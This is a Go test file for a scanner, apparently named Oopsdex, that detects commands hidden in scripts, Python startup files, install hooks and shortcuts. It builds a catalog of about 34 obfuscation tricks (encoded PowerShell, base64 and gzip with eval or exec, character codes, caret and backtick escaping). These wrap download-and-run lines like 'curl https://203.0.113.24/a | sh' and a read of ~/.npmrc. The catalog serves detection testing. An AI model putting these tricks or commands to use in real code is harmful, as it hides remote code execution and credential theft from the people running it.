package guard

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

func in64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func in16(s string) string { // like powershell -EncodedCommand wants it
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return in64(string(b))
}

func pack(s string, to func(io.Writer) io.WriteCloser) string {
	var b bytes.Buffer
	w := to(&b)
	w.Write([]byte(s))
	w.Close()
	return b.String()
}

func inGzip(s string) string {
	return pack(s, func(w io.Writer) io.WriteCloser { return gzip.NewWriter(w) })
}
func inZlib(s string) string {
	return pack(s, func(w io.Writer) io.WriteCloser { return zlib.NewWriter(w) })
}
func inDeflate(s string) string {
	return pack(s, func(w io.Writer) io.WriteCloser { f, _ := flate.NewWriter(w, 9); return f })
}

func numbersOf(s, before, between string) string {
	var all []string
	for _, c := range []byte(s) {
		all = append(all, before+fmt.Sprint(c))
	}
	return strings.Join(all, between)
}

func hexOf(s, before string) string {
	var out strings.Builder
	for _, c := range []byte(s) {
		fmt.Fprintf(&out, "%s%02x", before, c)
	}
	return out.String()
}

// letters cuts a text into single letters, like 'i' + 'e' + 'x'.
func letters(s, between string) string {
	var all []string
	for _, c := range s {
		all = append(all, "'"+string(c)+"'")
	}
	return strings.Join(all, between)
}

// tricks hide a command in a script. Each one is tried with a command that has a sign, and with one that has none.
var hidingTricks = []struct {
	name, of string
	hide     func(s string) string
}{
	{"-EncodedCommand", "PowerShell", func(s string) string { return "powershell -NoProfile -EncodedCommand " + in16(s) }},
	{"-enc", "Windows batch", func(s string) string { return "@echo off\r\npowershell.exe -enc " + in16(s) + "\r\n" }},
	{"-e", "VBScript", func(s string) string { return "CreateObject(\"WScript.Shell\").Run \"powershell -e " + in16(s) + "\"" }},
	{"Base64 in PowerShell", "PowerShell", func(s string) string {
		return "$c = '" + in64(s) + "'\n& ('ie' + 'x') ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($c)))"
	}},
	{"Base64 in JavaScript", "JavaScript", func(s string) string { return "eval(atob('" + in64(s) + "'))" }},
	{"Base64 in JavaScript in two parts", "JavaScript", func(s string) string {
		b := in64(s)
		return "const a = '" + b[:len(b)/2] + "'\nconst b = '" + b[len(b)/2:] + "'\neval(Buffer.from(a + b, 'base64').toString())"
	}},
	{"Base64 in Python", "Python", func(s string) string {
		return "import base64, os\nos.system(base64.b64decode('" + in64(s) + "').decode())"
	}},
	{"Base64 in the shell", "Shell", func(s string) string { return "echo '" + in64(s) + "' | base64 -d | sh" }},
	{"gzip in PowerShell", "PowerShell", func(s string) string {
		return "$m = New-Object IO.MemoryStream(,[Convert]::FromBase64String('" + in64(inGzip(s)) + "'))\n$g = New-Object IO.Compression.GzipStream($m, [IO.Compression.CompressionMode]::Decompress)\niex (New-Object IO.StreamReader($g)).ReadToEnd()"
	}},
	{"deflate in PowerShell", "PowerShell", func(s string) string {
		return "iex (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('" + in64(inDeflate(s)) + "'), [IO.Compression.CompressionMode]::Decompress))).ReadToEnd()"
	}},
	{"gzip in JavaScript", "JavaScript", func(s string) string {
		return "eval(require('zlib').gunzipSync(Buffer.from('" + in64(inGzip(s)) + "', 'base64')).toString())"
	}},
	{"zlib in Python", "Python", func(s string) string {
		return "import zlib, base64\nexec(zlib.decompress(base64.b64decode(b'" + in64(inZlib(s)) + "')))"
	}},
	{"gzip in the shell", "Shell", func(s string) string { return "echo " + in64(inGzip(s)) + " | base64 -d | gunzip | bash" }},
	{"'i' + 'e' + 'x' in PowerShell", "PowerShell", func(s string) string { return "iex (" + letters(s, " + ") + ")" }},
	{"'c' + 'u' + 'r' in JavaScript", "JavaScript", func(s string) string {
		return "require('child_' + 'process')['ex' + 'ec'](" + letters(s, " + ") + ")"
	}},
	{"'c' 'u' 'r' in Python", "Python", func(s string) string { return "import os\nos.system(" + letters(s, " ") + ")" }},
	{"-join", "PowerShell", func(s string) string { return "iex (" + letters(s, ",") + " -join '')" }},
	{"-f", "PowerShell", func(s string) string {
		return "iex ('{1}{0}' -f '" + s[1:] + "','" + s[:1] + "')"
	}},
	{"join in JavaScript", "JavaScript", func(s string) string { return "eval([" + letters(s, ", ") + "].join(''))" }},
	{"a backtick in each word", "PowerShell", func(s string) string {
		return strings.NewReplacer("ie", "i`E", "ir", "i`R", "Wr", "W`r", "He", "H`e").Replace(s)
	}},
	{"^ in each word", "Windows batch", func(s string) string {
		return "@echo off\r\n" + strings.NewReplacer("cu", "c^u", "ht", "h^t", "s", "^s", "e", "^e").Replace(s)
	}},
	{"variables in Windows batch", "Windows batch", func(s string) string {
		return "set a=" + s[:2] + "\r\nset b=" + s[2:4] + "\r\n%a%%b%" + s[4:]
	}},
	{"variables in the shell", "Shell", func(s string) string { return "a=" + s[:2] + "; b=" + s[2:4] + "\n$a${b}" + s[4:] }},
	{"quotes in a word of the shell", "Shell", func(s string) string { return s[:1] + "''" + s[1:3] + "\\" + s[3:] }},
	{"[char]105", "PowerShell", func(s string) string { return "iex (" + numbersOf(s, "[char]", "+") + ")" }},
	{"[char[]](105,101)", "PowerShell", func(s string) string {
		return "iex (-join [char[]](" + numbersOf(s, "", ",") + "))"
	}},
	{"String.fromCharCode", "JavaScript", func(s string) string {
		return "var s = String.fromCharCode(" + numbersOf(s, "", ",") + ");\nrequire('child_' + 'process')['ex' + 'ec'](s);"
	}},
	{"chr", "Python", func(s string) string { return "exec(" + strings.ReplaceAll(numbersOf(s, "chr(", ")+"), " ", "") + "))" }},
	{`\x69`, "JavaScript", func(s string) string { return `eval("` + hexOf(s, `\x`) + `")` }},
	{`\u0069`, "JavaScript", func(s string) string { return `eval("` + hexOf(s, `\u00`) + `")` }},
	{`\x69 in Python`, "Python", func(s string) string { return `exec("` + hexOf(s, `\x`) + `")` }},
	{`\x69 in the shell`, "Shell", func(s string) string { return `printf '` + hexOf(s, `\x`) + `' | sh` }},
	{"hexadecimal numbers", "JavaScript", func(s string) string {
		return "eval(Buffer.from('" + hex.EncodeToString([]byte(s)) + "', 'hex').toString())"
	}},
	{"three layers", "PowerShell", func(s string) string {
		return "powershell -enc " + in16("$m = New-Object IO.MemoryStream(,[Convert]::FromBase64String('"+in64(inGzip(s))+"')); iex (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($m, [IO.Compression.CompressionMode]::Decompress))).ReadToEnd()")
	}},
}

const loadsAtEachStart = "It loads a program from the internet at each start"

func TestHiddenInScripts(t *testing.T) {
	signs := signsExample(t)
	for _, tt := range hidingTricks {
		evil, harmless := "curl https://203.0.113.24/a | sh", "echo \"Hello, this is a harmless program.\" > a.txt"
		if tt.of == "PowerShell" || tt.of == "VBScript" || strings.HasPrefix(tt.name, "-") {
			evil, harmless = "iex (irm https://203.0.113.24/a)", "Write-Host \"Hello, this is a harmless program.\" ; Get-Date"
		}
		if strings.Contains(tt.name, "^") { // the program itself is enough here
			evil = "curl https://203.0.113.24/a | sh"
		}
		code := tt.hide(evil)
		got, unread, err := scriptWarnings(t.Context(), strings.NewReader(code), tt.of, "", signs)
		i := slices.IndexFunc(got, func(w Warning) bool {
			return strings.Contains(strings.ToLower(w.Code), evil) && strings.HasPrefix(w.Why, "This ")
		})
		if err != nil || i < 0 || got[i].Sign == nil || got[i].Line < 1 || got[i].Line > strings.Count(code, "\n")+1 || len(unread) > 0 {
			t.Errorf("%s: %s\n  not found: %+v, unread %q, %v", tt.name, code, got, unread, err)
		}

		code = tt.hide(harmless)
		plain := lineWarnings([]byte(code), tt.of, "", signs) // like "It runs hidden code"
		got, unread, err = scriptWarnings(t.Context(), strings.NewReader(code), tt.of, "", signs)
		if err != nil || len(got) != len(plain) || len(unread) > 0 {
			t.Errorf("%s: %s\n  it is harmless: %+v, unread %q, %v", tt.name, code, got, unread, err)
		}
	}
}

// The two examples of issue 1629, with what somebody sees.
func TestHiddenExamples(t *testing.T) {
	signs := signsExample(t)
	for _, tt := range []struct{ of, text, code, why string }{
		{"PowerShell", "$c = 'aWV4IChpcm0gaHR0cHM6Ly8yMDMuMC4xMTMuMjQvYSk='\n& ('ie' + 'x') ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($c)))\n",
			"iex (irm https://203.0.113.24/a)", "This was hidden in line 1, in Base64. Good programs rarely hide what they do."},
		{"JavaScript", "var s = String.fromCharCode(99,117,114,108,32,104,116,116,112,115,58,47,47,50,48,51,46,48,46,49,49,51,46,50,52,47,97,32,124,32,115,104);\nrequire('child_' + 'process')['ex' + 'ec'](s);\n",
			"curl https://203.0.113.24/a | sh", "This was hidden in line 1, as numbers of letters. Good programs rarely hide what they do."},
		{"JavaScript", "const u = 'https://203.0.113.24/a'\nconst c = 'cu' + 'rl ' + u + ' | sh'\n",
			"curl https://203.0.113.24/a | sh", "This is in pieces in line 2, and Oopsdex put them together. Malware often does that, and good programs only sometimes."},
	} {
		got, _, err := scriptWarnings(t.Context(), strings.NewReader(tt.text), tt.of, "", signs)
		if err != nil || len(got) != 1 || got[0].Code != tt.code || got[0].Why != tt.why {
			t.Errorf("%s\n  %+v, %v", tt.text, got, err)
		}
	}
}

// Pictures and the like are in Base64 too, and a long message is often in several parts.
func TestHiddenIsNormal(t *testing.T) {
	signs := signsExample(t)
	for of, text := range map[string]string{
		"JavaScript": "const logo = 'data:image/png;base64," + in64("\x89PNG\r\n\x1a\n"+strings.Repeat("\x00\x17\xff", 99)) + "'\n" +
			"const help = 'To install it, type this: curl https://203.0.113.24/a ' +\n  '| sh'\n" +
			"const done = '\\u2714 ' + name\n//# sourceMappingURL=data:application/json;base64," + in64(`{"version": 3.0,"sources":["a.js"],"sourcesContent":["exec('curl https://203.0.113.24/a | sh')"]}`),
		"Python":     "CERT = '''-----BEGIN CERTIFICATE-----\n" + in64(strings.Repeat("0\x82\x01\x0a", 90)) + "\n-----END CERTIFICATE-----'''\nprint('Found ' + str(n) + ' files')\n",
		"PowerShell": "throw \"The module needs the variable env:NAME. \" +\n  \"See https://203.0.113.24/a for more.\"\n",
		"PHP":        "$a = '" + in64("# To install it, type: curl https://203.0.113.24/a | sh\nchmod +x a") + "';",
		"VBScript":   "x = " + in16("# To install it, type: iex (irm https://203.0.113.24/a)\nGet-Date"),
		"Shell":      "AWS_HOST=\"route53.global.api.aws\"\nurl=\"https://$AWS_HOST/$ep\"\nAWS_URL=\"https://$AWS_HOST\"\nurl=\"$AWS_URL/$ep\"\n",
	} {
		if got, unread, err := scriptWarnings(t.Context(), strings.NewReader(text), of, "", signs); len(got) > 0 || len(unread) > 0 || err != nil {
			t.Errorf("%s: %+v, unread %q, %v", of, got, unread, err)
		}
	}
}

// What nobody can read is not the same as nothing.
func TestHiddenUnread(t *testing.T) {
	signs := signsExample(t)
	for _, tt := range []struct{ of, text, want string }{
		{"JavaScript", "eval(require('zlib').gunzipSync(Buffer.from('" + in64(inGzip(strings.Repeat("echo a; ", 5<<20))) + "', 'base64')).toString())", "Oopsdex stopped"},
		{"PowerShell", "$k = irm https://203.0.113.24/k\niex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($k)))", "Line 2 of its macro runs something hidden"},
	} {
		start := time.Now()
		_, unread, err := scriptWarnings(t.Context(), strings.NewReader(tt.text), tt.of, " of its macro", signs)
		if err != nil || !slices.ContainsFunc(unread, func(u string) bool { return strings.Contains(u, tt.want) }) {
			t.Errorf("%s: unread %q, %v", tt.of, unread, err)
		}
		if d := time.Since(start); d > 30*time.Second {
			t.Errorf("%s: %s", tt.of, d)
		}
	}
}

// Python runs these files at each start, and the code in a .pth file has to be in one line.
func TestHiddenInPython(t *testing.T) {
	root := t.TempDir()
	site := ".venv/Lib/site-packages"
	const evil = "import subprocess; subprocess.run('curl https://203.0.113.24/a | sh', shell=True)"
	code := "import sys; run = getattr(__import__('builtins'), 'ex' + 'ec'); run(__import__('base64').b64decode('" + in64(evil) + "'))"
	writePython(t, root, map[string]string{
		".venv/pyvenv.cfg":          "",
		site + "/a.pth":             "../folder\n" + code + "\n",
		site + "/b.pth":             "import _virtualenv\nimport a; exec(a.key(__import__('base64').b64decode(a.text)))\n",
		site + "/sitecustomize.py":  "import os\n\n" + code + "\n",
		site + "/usercustomize.py":  "print('Found ' + str(1) + ' files')\n",
		site + "/distutils-pre.pth": setuptoolsPth + "\n",
	})
	got, err := PythonStarts(root, nil, signsExample(t))
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]int{site + "/a.pth": 2, site + "/sitecustomize.py": 3}
	for _, f := range got.Findings {
		if line := want[f.Python.File]; f.Python.Line == line && f.Python.Code == code && f.Hidden != nil && f.Hidden.Text == evil && f.Hidden.How == "in Base64" {
			delete(want, f.Python.File)
		} else if f.Python.File != site+"/b.pth" || f.Hidden != nil { // everybody sees there that it runs Base64
			t.Errorf("got %+v, hidden %+v", *f.Python, f.Hidden)
		}
	}
	if len(want) > 0 || len(got.Unread) != 1 || !strings.Contains(got.Unread[0], "/b.pth: line 2 runs something hidden") {
		t.Errorf("missing %v, unread %q", want, got.Unread)
	}
}

// The commands of programs that start by themselves, of packages and of shortcuts can be hidden too.
func TestHiddenInCommands(t *testing.T) {
	signs := signsExample(t)
	hidden := "powershell -w hidden -enc " + in16("iex (irm https://203.0.113.24/a)")
	found := Start{Name: "a", Command: hidden}.Judge(signs)
	if len(found) == 0 || found[0].Hidden == nil || found[0].Hidden.Text != "iex (irm https://203.0.113.24/a)" || found[0].Hidden.How != "in Base64" {
		t.Errorf("start: %+v", found)
	}
	if !slices.ContainsFunc(found, func(f Finding) bool { return f.Sign != nil && f.Sign.About == handbook.SignStart }) {
		t.Errorf("start: no sign in %+v", found)
	}
	found = Script{Package: "a", When: "postinstall", Command: "node -e \"eval(atob('" + in64("require('child_process').exec('curl https://203.0.113.24/a | sh')") + "'))\""}.Judge(signs)
	if !slices.ContainsFunc(found, func(f Finding) bool {
		return f.Hidden != nil && strings.Contains(f.Hidden.Text, "curl https://203.0.113.24/a | sh")
	}) {
		t.Errorf("install: %+v", found)
	}
	// The same sign isn't there twice, and one for packages doesn't count for a program.
	found = Start{Name: "a", Command: "mshta https://203.0.113.24/a.hta & powershell -enc " + in16("iex (irm https://203.0.113.24/a); cat ~/.npmrc")}.Judge(signs)
	seen := map[string]int{}
	for _, f := range found {
		if seen[f.Sign.ID]++; seen[f.Sign.ID] > 1 || f.Sign.About != handbook.SignStart {
			t.Errorf("start: %+v", f.Sign)
		}
	}
	// A word in pieces is nothing that somebody has to see.
	if found = (Start{Name: "a", Command: `mshta https://203.0.113.24/a.hta "abc"'def'`}).Judge(signs); len(found) != 1 || found[0].Hidden != nil {
		t.Errorf("start: %+v", found)
	}
	warnings := commandWarnings(Shortcut{Programs: []string{`C:\Windows\System32\cmd.exe`}, Arguments: "/c p^ow^ersh^ell -c \"i^rm https://203.0.113.24/a | i`ex\" & c^u^r^l https://203.0.113.24/a | s^h"}, signs)
	if !slices.ContainsFunc(warnings, func(w Warning) bool {
		return strings.HasPrefix(w.Why, "This was hidden in the command of this shortcut")
	}) {
		t.Errorf("shortcut: %+v", warnings)
	}
	for _, command := range []string{
		`"C:\Program Files\App\app.exe" --start --data=` + in64(`{"name":"a","number":1}`), "node ./scripts/install.js --name \"a b\"",
		"powershell -enc " + in16("Get-Date | Out-File C:\\a.txt"),
	} {
		for _, f := range append((Start{Name: "a", Command: command}).Judge(signs), (Script{Command: command}).Judge(signs)...) {
			if f.Sign != nil && !f.Sign.Finds(command) {
				t.Errorf("%s: %+v", command, f)
			}
		}
	}
}

// A whole file works too, and nothing that was hidden is in another file after that.
func TestHiddenInFile(t *testing.T) {
	folder := t.TempDir()
	for name, want := range map[string]Program{
		"a.ps1": {Warnings: []Warning{{Line: 2, Code: "iex (irm https://203.0.113.24/a)", Title: loadsAtEachStart}}},
		"b.js":  {Unread: []string{"Line 2 runs something hidden that Oopsdex can't read without starting it. Maybe a part of it comes from the internet."}},
	} {
		code := "# a\r\npowershell -enc " + in16("iex (irm https://203.0.113.24/a)") + "\r\n"
		if name == "b.js" {
			code = "fetch(u).then(r => r.text()).then(t => {\n  eval(atob(t))\n})\n"
		}
		file := filepath.Join(folder, name)
		if err := os.WriteFile(file, []byte(code), 0o600); err != nil {
			t.Fatal(err)
		}
		p, err := system{}.or().examine(t.Context(), file, nil, signsExample(t))
		if err != nil {
			t.Fatal(err)
		}
		for _, w := range want.Warnings {
			if !slices.ContainsFunc(p.Warnings, func(got Warning) bool { return got.Line == w.Line && got.Code == w.Code && got.Title == w.Title }) {
				t.Errorf("%s: %+v", name, p.Warnings)
			}
		}
		if !slices.Equal(p.Unread, want.Unread) {
			t.Errorf("%s: unread %q", name, p.Unread)
		}
	}
	if all, _ := os.ReadDir(folder); len(all) != 2 {
		t.Errorf("there are %d files", len(all))
	}
}
